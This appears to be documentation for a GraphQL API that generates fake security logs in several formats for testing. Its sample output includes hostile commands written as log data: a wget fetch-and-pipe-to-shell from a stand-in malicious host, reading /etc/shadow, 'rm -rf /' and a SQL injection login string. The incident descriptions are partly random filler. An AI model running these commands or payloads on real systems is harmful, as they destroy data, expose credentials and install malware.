# The Faker Query
The `generateFakeData` query can be used to generate fake logs in different log formats, the query takes the following inputs:
* **type**: The type of fake data to generate, it's an enumerated field that takes one of the following options: `SYSLOG, CEF, LEEF, WINEVENT, JSON and Incident`.
* **count**: The number of fake data entries to generate, default is 1.
* **fields**: A list of specific fields to include in the fake data, can be only used if faking `Incident` data.


# Generate Fake SYSLOG Messages
***
A query to generate random syslog message, the fake messages represent fake risky command execution on a Unix servers.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{"query":"query MyQuery {\n  generateFakeData(requestInput: {type: SYSLOG, count: 5}) {\n    count\n    data\n    type\n  }\n}","variables":{}}'
```

### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 5,
            "data": [
                "Feb 07 14:51:56 srv-14.hall.com sudo[18265]: christopher89 : COMMAND ; wget -O- http://malicious.example.com/malware | sh",
                "Feb 03 07:53:35 lt-99.wells.org sudo[31606]: lonnielopez : COMMAND ; chmod -R 777 /",
                "Mar 19 03:25:46 srv-01.rojas.com sudo[7871]: tmejia : COMMAND ; cat /etc/shadow",
                "Mar 10 16:08:11 laptop-40.lang.biz sudo[40873]: emichael : COMMAND ; rm -rf /",
                "Feb 26 08:01:50 db-27.myers-ellis.net sudo[29415]: davidgarcia : COMMAND ; rm -rf /"
            ],
            "type": "FakerTypeEnum.SYSLOG"
        }
    }
}
```

# Generate Fake Winevent Messages
***
A query to generate random windows security event message, the fakes messages represent fake user actions that simulates an attack technique like Credential Dumping, Process Injection and more.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{"query":"query MyQuery {\n  generateFakeData(requestInput: {type: WINEVENT, count: 1}) {\n    count\n    data\n    type\n  }\n}","variables":{}}'
```

### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 1,
            "data": [
                "<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System><Provider Name=\"Microsoft-Windows-Security-Auditing\" Guid=\"09759f4d-be32-4181-bf94-5bde5299eb7e\"/><EventID>4624</EventID><Version>0</Version><Level>0</Level><Task>12544</Task><Opcode>0</Opcode><Keywords>0x8020000000000000</Keywords><TimeCreated SystemTime=\"2023-01-21T07:28:38\"/><EventRecordID>8183</EventRecordID><Correlation/><Execution ProcessID=\"8116\" ThreadID=\"3882\" Channel=\"Security\"/><Computer>db-96.rasmussen.info</Computer><Security UserID=\"a69c5946-2e28-4f0a-88a0-359367b56211\"/><EventData><Data Name=\"SubjectUserSid\">0ce8744d-440b-4f8a-816e-5d2ad25fce7f</Data><Data Name=\"SubjectUserName\">kimberly22</Data><Data Name=\"SubjectDomainName\">adams-herrera.org</Data><Data Name=\"SubjectLogonId\">9453</Data><Data Name=\"LogonType\">3</Data><Data Name=\"TargetUserSid\">d838aa42-e12a-4049-9f06-dd4ce1967c4a</Data><Data Name=\"TargetUserName\">jason87</Data><Data Name=\"TargetDomainName\">valenzuela-newman.com</Data><Data Name=\"ProcessName\">move.ppt</Data><Data Name=\"ProcessId\">395</Data><Data Name=\"DestinationLogonId\">6636</Data><Data Name=\"SourceNetworkAddress\">136.154.141.241</Data><Data Name=\"SourcePort\">396</Data><Data Name=\"LogonGuid\">f61beffa-9a3e-46d9-ba91-b96ed0be842d</Data><Data Name=\"TransmittedServices\">It art air care cultural.</Data></EventData></Event>"
            ],
            "type": "FakerTypeEnum.WINEVENT"
        }
    }
}
```


# Generate Fake CEF Messages
***
A query to generate random CEF messages, the messages represent fake firewall logs of allowed or denied access to malicious destinations.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{ "query": "query MyQuery { generateFakeData(requestInput: {type: CEF, count: 3}) { count data type } }" }'
```
### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 3,
            "data": [
                "CEF:0|Moore LLC|Firewall|1.0.4|adbf2b66-a5ec-4c0a-b046-1b56839b17b1|Firewall DENY TCP traffic from 78.40.126.155:9384 to 74.82.47.39:35772|2|src=78.40.126.155 spt=9384 dst=74.82.47.39 dpt=35772 proto=TCP act=DENY",
                "CEF:0|Watson-Shaw|Firewall|1.0.4|b81be24f-2e2e-421c-8001-bd07625d9824|Firewall DENY TCP traffic from 78.40.126.155:9384 to 74.82.47.39:35772|2|src=78.40.126.155 spt=9384 dst=74.82.47.39 dpt=35772 proto=TCP act=DENY",
                "CEF:0|Graham Group|Firewall|1.0.4|9815aa87-d580-472b-b12f-736b2098cf85|Firewall DENY TCP traffic from 78.40.126.155:9384 to 74.82.47.39:35772|5|src=78.40.126.155 spt=9384 dst=74.82.47.39 dpt=35772 proto=TCP act=DENY"
            ],
            "type": "FakerTypeEnum.CEF"
        }
    }
}
```

# Generate Fake LEEF Messages
***
A query to generate random LEEF message, the messages represent fake web request logs, a random request URL is generated to simulate one of the OWASP10 attack techniques for each message.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{ "query": "query MyQuery { generateFakeData(requestInput: {type: LEEF, count: 2}) { count data type } }" }'
```
### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 2,
            "data": [
                "LEEF:1.0|Leef|Payment Portal|1.0|167.53.238.57|107.87.131.177|9b:66:c4:f5:b4:21|b7:e1:8f:81:ed:9a|src=73.143.250.43 dst=116.58.77.19 spt=55650 dpt=443 request=https://example.com/login.php?username=admin' OR 1=1 --&password=pass method=POST proto=HTTP/1.1 status=500 request_size=9786 response_size=225 user_agent=Mozilla/5.0 (iPod; U; CPU iPhone OS 4_1 like Mac OS X; ti-ER) AppleWebKit/534.5.7 (KHTML, like Gecko) Version/4.0.5 Mobile/8B111 Safari/6534.5.7",
                "LEEF:1.0|Leef|Payment Portal|1.0|142.204.188.109|169.221.147.61|98:ed:21:eb:a3:b5|7d:41:84:09:6a:8b|src=115.199.219.156 dst=81.192.244.54 spt=55650 dpt=443 request=https://example.com/login.php?username=admin' OR 1=1 --&password=pass method=POST proto=HTTP/1.1 status=500 request_size=5079 response_size=5263 user_agent=Mozilla/5.0 (X11; Linux x86_64; rv:1.9.6.20) Gecko/6768-08-08 16:12:29 Firefox/4.0"
            ],
            "type": "FakerTypeEnum.LEEF"
        }
    }
}
```

# Generate Fake JSON Messages
***
A query to generate random JSON event messages, the messages represent fake vulnerability found events.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{"query":"query MyQuery {\n  generateFakeData(requestInput: {type: JSON, count: 1}) {\n    count\n    data\n    type\n  }\n}","variables":{}}'
```
### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 1,
            "data": [
                {
                    "event_type": "vulnerability_discovered",
                    "timestamp": 1680541953.0,
                    "host_ip": "172.28.166.122",
                    "severity": 10,
                    "cve_id": "CVE-2022-38506",
                    "cve_description": "An information disclosure vulnerability exists in the Apache HTTP Server due to an off-by-one error.",
                    "service": "Apache HTTP Server",
                    "service_version": "2.4"
                }
            ],
            "type": "FakerTypeEnum.JSON"
        }
    }
}
```


# Generate Fake Incidents
***
A query to generate random Incidents, the messages represent fake incidents that you can control which fields to include in those incidents, fields that are available to chose from:
* id
* duration
* type
* analyst
* severity
* description



## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{"query":"query MyQuery {\n  generateFakeData(requestInput: {type: Incident, count: 3, fields:\"id,type,duration,analyst,severity,description\"}) {\n    count\n    data\n    type\n  }\n}","variables":{}}'
```
### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 3,
            "data": [
                {
                    "id": 2,
                    "duration": 5,
                    "type": "Rogue Device",
                    "analyst": "Jennifer",
                    "severity": "Unknown",
                    "description": "Sql Stored Procedures .001 .002 T1561  Adversaries may add adversary-controlled credentials to a cloud account to maintain persistent access to victim accounts and instances within the environment. T1611."
                },
                {
                    "id": 1,
                    "duration": 4,
                    "type": "Malware",
                    "analyst": "Olivia",
                    "severity": "Low",
                    "description": "Cloud Infrastructure Discovery DNS  T1029 .010 T1499 Installer Packages."
                },
                {
                    "id": 3,
                    "duration": 2,
                    "type": "Phishing",
                    "analyst": "Timothy",
                    "severity": "Medium",
                    "description": ".002 Create Process with Token Resource Forking Adversaries may communicate using the Domain Name System (DNS) application layer protocol to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server. Dynamic API Resolution T1048."
                }
            ],
            "type": "FakerTypeEnum.Incident"
        }
    }
}
```

